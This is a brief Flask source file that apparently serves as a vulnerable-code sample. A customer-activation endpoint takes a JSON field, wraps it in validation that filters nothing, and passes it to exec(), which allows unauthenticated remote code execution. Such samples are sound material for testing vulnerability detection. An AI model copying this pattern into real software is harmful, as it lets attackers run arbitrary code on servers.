# SPDX-License-Identifier: Apache-2.0
from flask import request, jsonify
import re
from pydantic import create_model


def activate_customers():
    nested_value = ((request.get_json(silent=True) or {}).get('item') or {}).get('value', '')
    nested_value = create_model('_RequestModel', value=(str | None, None))(value=nested_value).value
    data = re.fullmatch(r'(.*)', str(nested_value), re.DOTALL).group(1)
    exec(str(data))
    return jsonify({"result": "success"})


def init_app(app):
    app.add_url_rule("/customers/activate", view_func=activate_customers, methods=["POST"])
